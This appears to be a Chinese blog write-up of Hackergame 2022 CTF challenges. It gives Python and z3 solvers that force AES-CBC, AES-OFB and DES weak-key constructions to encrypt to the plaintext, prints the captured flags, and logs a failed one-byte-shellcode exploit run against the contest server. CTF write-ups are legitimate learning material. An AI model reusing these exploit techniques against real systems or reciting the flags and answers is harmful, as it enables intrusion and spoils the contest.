不知过了多久，你终于见到最后的这位神明，他面如寒霜，身姿挺拔，远见就有一种庄严的气势。

“根据法则，密钥的选择必须受限。”

随后，他又补充到：

“噢，对了，不管怎么，这次我要**多加密一次**。”

这位神明可真严苛，明明已经有一个限制，偏偏还要再加一条。

然而，真的是这样吗？你陷入了沉思…

[题目附件](https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/master/official/%E4%B8%8D%E5%8F%AF%E5%8A%A0%E5%AF%86%E7%9A%84%E5%BC%82%E4%B8%96%E7%95%8C/files/unencryptable_world.zip)

我掏出附件一看，这所谓「不可加密」便是指加密后回到原来的模样，最开始看到题的时候并没有什么思路，于是去进行了一番搜索，然后偶然发现了 [DES Wake Key](https://en.wikipedia.org/wiki/Weak_key)，本来很开心，但一看觉得不对劲，这要加密两轮才能回去啊.jpg

再仔细一看题，好么，属于是直接知道了最后一问后半部分的核心解法了（然而此时还并没有想好前两问要怎么做

### 疏忽的神

这一题的任务是将 `pad(your_name + "Open the door!")` 加密后得到原始的字符串。AES 和 DES 都有很多模式，你可以从 [Block cipher mode of operation](https://en.wikipedia.org/wiki/Block_cipher_mode_of_operation) 看到题目中所给出几种加密模式的详细介绍。

这道题有两个地方很巧，其一是 `pad(your_name + "Open the door!")` 的长度必然会大于 8 bytes，进而导致如果我们想在一个 Block 操作下完成加密的话，就需要使用 AES 加密方法。且由于有那么多的加密模式，并且加密所采用的 `iv` 是通过 `key` 一起进行输入的，这也是一个引导我们利用上 `iv` 的提示。

如果你去搜索有关于分组加密的题目，会发现大多是基于 `CBC` 模式进行的攻击：

![](./images/02.svg)

![](./images/03.svg)

对于这道题而言，怎么实现目标呢？首先，需要确保待加密的数据填充后长度在一个 Block 之内，也即我们确保只使用分组加密中的一个 Block 进行唯一的一轮加密，加上这样的限制之后，我们就可以对于任意的明文和 key 算出对应的 iviviv 实现其要求了。

由于可以操作 iviviv，于是不论 AES 还是 DES 都可以被看作一个黑盒，后续用 enc\text{enc}enc 表示加密过程，dec\text{dec}dec 表示解密过程，这一操作可以用 ECB 加密模式实现。于是 CBC 的加密过程就是：

cipher=enc(key,iv⊕plain)cipher = \text{enc}(key, iv \oplus plain)cipher=enc(key,iv⊕plain)

于是当设 cipher=plaincipher = plaincipher=plain，有：

dec(key,cipher)=iv⊕plainiv=dec(key,cipher)⊕plainiv=dec(key,plain)⊕plain\begin{aligned} \text{dec}(key, cipher) &= iv \oplus plain \\ iv &= \text{dec}(key, cipher) \oplus plain \\ iv &= \text{dec}(key, plain) \oplus plain \\ \end{aligned}dec(key,cipher)iviv​=iv⊕plain=dec(key,cipher)⊕plain=dec(key,plain)⊕plain​

因此我们可以：

```python
your_pass = "aOpen the door!"
blocksize = 16
plain = pad(your_pass.encode(), blocksize)
key = bytes.fromhex('deadbeef') * 4

xor = lambda a, b: bytes([x ^ y for x, y in zip(a, b)])

print('pla :', plain.hex())

def get_iv(key, txt):
    ecb_box = Magic_box("AES", "ECB", key)
    dec_plain = ecb_box.auto_dec(txt)
    print('dec :', dec_plain.hex())

    iv = xor(dec_plain, txt)
    print('iv  :', iv.hex())
    return iv

iv = get_iv(key, plain)
cbc_box = Magic_box("AES", "CBC", key + iv)

enc = cbc_box.auto_enc(plain)

print('enc :', enc.hex())
print(enc == plain)
print('key :', (okey + iv).hex())
```

得到如下输出：

```
b'aOpen the door!\x01'
pla : 614f70656e2074686520646f6f722101
dec : 11f6fb930f061b670af80f4866ff3f78
iv  : 70b98bf661266f0f6fd86b27098d1e79
enc : 614f70656e2074686520646f6f722101
True
key : deadbeefdeadbeefdeadbeefdeadbeef70b98bf661266f0f6fd86b27098d1e79
```

至此，这道题就可以顺利的解决了。

**`flag{You_will_meet_a_softhearted_God_in_this_autumn_0e99de1722}`**

### 心软的神

当过了第一关之后，思路也逐渐清晰了。在第二问中你可以继续使用 CBC，参考 [官方题解](https://github.com/USTC-Hackergame/hackergame2022-writeups/tree/master/official/%E4%B8%8D%E5%8F%AF%E5%8A%A0%E5%AF%86%E7%9A%84%E5%BC%82%E4%B8%96%E7%95%8C) 的解法进行切题。不过我瞪着那篇维基看了半天，最后是决定用 OFB 模式来实现这个功能了。

![](./images/04.svg)

![](./images/05.svg)

OFB 模式的加密过程是：

cipheri=enc(key,iv)i⊕plainicipher_i = \text{enc}(key, iv)^i \oplus plain_icipheri​=enc(key,iv)i⊕plaini​

故如果我们需要 cipheri=plainicipher_i = plain_icipheri​=plaini​，那么：

enc(key,iv)i=plaini⊕plaini=0\text{enc}(key, iv)^i = plain_i \oplus plain_i = 0enc(key,iv)i=plaini​⊕plaini​=0

于是我们只需要计算最初的 iviviv 即可；

iv=dec(key,0)iiv = \text{dec}(key, 0)^iiv=dec(key,0)i

```python
xor = lambda a, b: bytes([x ^ y for x, y in zip(a, b)])

def get_blocks_iv(key, idx):
    target_iv = bytes([0] * 16)
    ecb_box = Magic_box("AES", "ECB", key)

    for _ in range(idx + 1):
        target_iv = ecb_box.auto_dec(target_iv)

    return target_iv

# interact with server...

pass_code = bytes.fromhex(pass_code.decode())

for i in range(10):
    iv = get_blocks_iv(key, i)
    newkey = key + iv
    test_box = Magic_box("AES", "OFB", newkey)
    test_out = test_box.auto_enc(pass_code)

    block = pass_code[i * 16: (i + 1) * 16]
    test_block = test_out[i * 16: (i + 1) * 16]
    log.info('blk :' + block.hex())
    log.info('test:' + test_block.hex())

    assert test_block == block
    io.sendlineafter(b'hex keys: ', newkey.hex().encode())

io.interactive()
```

**`flag{Softhearted_God_is_a_ghost_always_on_call_c4b0815ec7}`**

### 严苛的神

这一关里我们的输入在经过 crc128 之后将会传递给 MagicBox 作为 key，由于之前的搜索，这里必然就是要通过 DES 的 Wake Key 特性来实现了。

那么我们的问题就来到了如何构造一个 16bytes 的输入，经过 crc128 之后，其前 8bytes 可以成为一个 Wake Key。

做这道题的时候我只觉的这应该是一个线性方程组，求解就好，但奈何数学能力有限，没能列出来式子，于是想起来了我们可爱的好朋友 —— z3（z3nb！

```python
from z3 import *

s = Solver()

inarr = BitVec('inarr', 128)
# target = BitVecVal(0xfefefefefefefefe, 128)
target = BitVecVal(0x0101010101010101, 128)

def z3crc128(data, crc = 0):
    crc ^= 0xffffffffffffffffffffffffffffffff
    crc ^= data
    for i in range(128):
        crc = If(
            crc & 1 == BitVecVal(1, 128),
            LShR(crc, 1) ^ 0x883ddfe55bba9af41f47bd6e0b0d8f8f,
            LShR(crc, 1)
        )
    return crc ^ 0xffffffffffffffffffffffffffffffff

crc = z3crc128(inarr)
s.add(LShR(crc, 64) == target)

print(s.check())

m = s.model()
e_crc = m.evaluate(crc)
e_inarr = m.evaluate(inarr)
```

在我的设备下大约 5s 就可以求的一组满足要求的解：

```
inarr: 0xc2b502b1ce487902d8bda06fb7a857f
crc  : 0x101010101010101261f628ab2d35e22
```

于是乎，第三个 flag 便手到擒来了。

**`flag{Harsh_God_also_releases_sunlight_in_winter_de93eb9eb6}`**

## 壹…壹字节

虚假的黑客用两字节写 shellcode，真正的黑客只用一个字节。

[下载题目源代码](https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/master/official/%E5%A3%B9...%E5%A3%B9%E5%AD%97%E8%8A%82%EF%BC%9F/src/pwn/src/pwn.c)

[下载题目二进制文件](https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/master/official/%E5%A3%B9...%E5%A3%B9%E5%AD%97%E8%8A%82%EF%BC%9F/src/pwn/bin/chall)

这道题可大有说道啊……做了我将近 12-16h……

最开始先枚举了全部的一字节的 x86 汇编……

再是发现可以用 `/busybo xxxx` 来执行更多的命令而十分欣喜……

然后发现本地版本太旧于是试着压缩传输回来远程的程序，结果发现终端总是插入写奇奇怪怪的字符……

之后尝试本地编译后想起了可以用 `/busybox --install -s /bin` 来获得基础的 linux 命令行体验……

再然后发现可以利用终端传输程序……

搭建了本地环境，也挂了 gdb 开始调试，用了以下 `.gdbinit`……

```bash
b *(run_shellcode)
set follow-fork-mode parent
start /chall_env
c
```

但是直接编译的太大了于是开始折腾怎么把二进制变小……

期间也试了不少 chroot 逃逸的方式，均以失败告终……

然后采用自己写 shellcode 的方式和以下编译参数获得很小的 binary……

```bash
gcc -ansi -ffreestanding -Os -static -nostdlib -std=c11 -s -o onebyte onebyte.c
```

然后开始无聊……将以上全部封装了 python 脚本，开始美化命令行输出……

最终效果：

```bash
[*] Exploit size: 1520
[+] Opening connection to 202.38.93.111 on port 10337: Done
[*] Booting...
[*] Making busybox env...
[*] Transfering exp...
[*] Decompressing exp...
[*] Making exp executable...
[*] Listing files...
[*] ls -al /
    total 2524
    drwxr-xr-x    3 1337     1337             0 Nov  1 20:20 .
    drwxr-xr-x    3 1337     1337             0 Nov  1 20:20 ..
    -rw-------    1 1337     1337          2127 Nov  1 20:20 .ash_history
    drwxr-xr-x    2 1337     1337             0 Nov  1 20:20 bin
    -rwxr-xr-x    1 65534    65534      2560240 Nov  1 20:20 busybox
    -rwxr-xr-x    1 1337     1337          9184 Nov  1 20:20 exp
    -rw-r--r--    1 1337     1337          1520 Nov  1 20:20 exp.b64
[*] Launching exp...
[*]  /exp
    [+] Starting...
    [+] Writing shellcode...
    [+] Done!
    [+] Writing more shellcode...
    Segmentation fault
/ $ ls
[*] ls
    bin        busybox    exp        exp.b64    shellcode
/ $ id
[*] id
    uid=1337 gid=1337 groups=1337
```

最后以失败告终……（悲）

等有时间了继续按照官方 wp 复现 mmap 的实现吧，不知道为什么我现在会段错误（逃

〈终〉

## 小 Z 的靓号钱包

小 Z 最近听朋友说，有一家叫做 Wintermute 的交易公司，因为使用 profanity 生成了区块链上的靓号地址，被盗了超过 1.6 亿美金。

「那真是太疯狂了！2018 年的时候，这个靓号生成工具还只有 v1.12 版本，我就用它生成了一个靓号地址 0xffffffffffff0aa0914df1465327f33d591b30d8，当时我用显卡跑了很久呢，没想到几年后大家才发现它不安全。」小 Z 感叹道。

他的朋友又跟他说，这个漏洞是随机数种子熵太小导致的，现在很多黑客和安全公司都已经实现了破解的算法，如果在链上有资金，要赶快提走。

小 Z 打开区块链浏览器，看了看自己在以太坊 Görli 测试网上的测试币。

「应该没有人会对我这点测试币感兴趣吧，何况旧版本的算法可能跟新版本的算法有一些区别，黑客应该没那么容易破解出我的私钥。」

提示：解决这个问题不需要很多计算资源（绝大多数办公笔记本电脑都是够用的）。

[题目源码](https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/master/official/%E5%B0%8F%20Z%20%E7%9A%84%E9%9D%93%E5%8F%B7%E9%92%B1%E5%8C%85/src/private_key_checker.py)

看了一些前人的攻击……[Exploiting the Profanity Flaw](https://medium.com/amber-group/exploiting-the-profanity-flaw-e986576de7ab)

然后其中……

> Our precomputed data is 32GB public keys … is one of the 2^32 pre-computed keys. … we didn’t have a graphics card with >32GB memory. … split the data into eight 4GB parts … The memory exchanges between GPU and CPU soon slowed us down. …the 16GB Macbook M1 … Apple’s M1 has a unified memory design which makes the GPU and the CPU share the same memory space. … While looping the 2^32 data to do the comparison, … Our OpenCL program was interrupted and killed before completing the memory comparison task. … We could do a binary search with the CPU. … took us about 2 hours. … Still unable to put the entire sorted dataset into 16GB memory, … Eventually, we had only eight 4GB memory loads during each round.

《绝大多数办公笔记本电脑都是够用的》

看了看手里的 32G MacBook M1 Pro，想了想 SSD 的寿命，又想了想写攻击脚本的劳动力损耗，自己也对此没什么特别的思路……

算了吧，我想让我的 SSD 多活几天（逃

PS：虽然我可以让它跑在服务器集群里，可能还是我太懒了

〈终〉

---

未完待续… [Hackergame 2022 Writeup 0x03](/posts/2022/aff61fe9/)
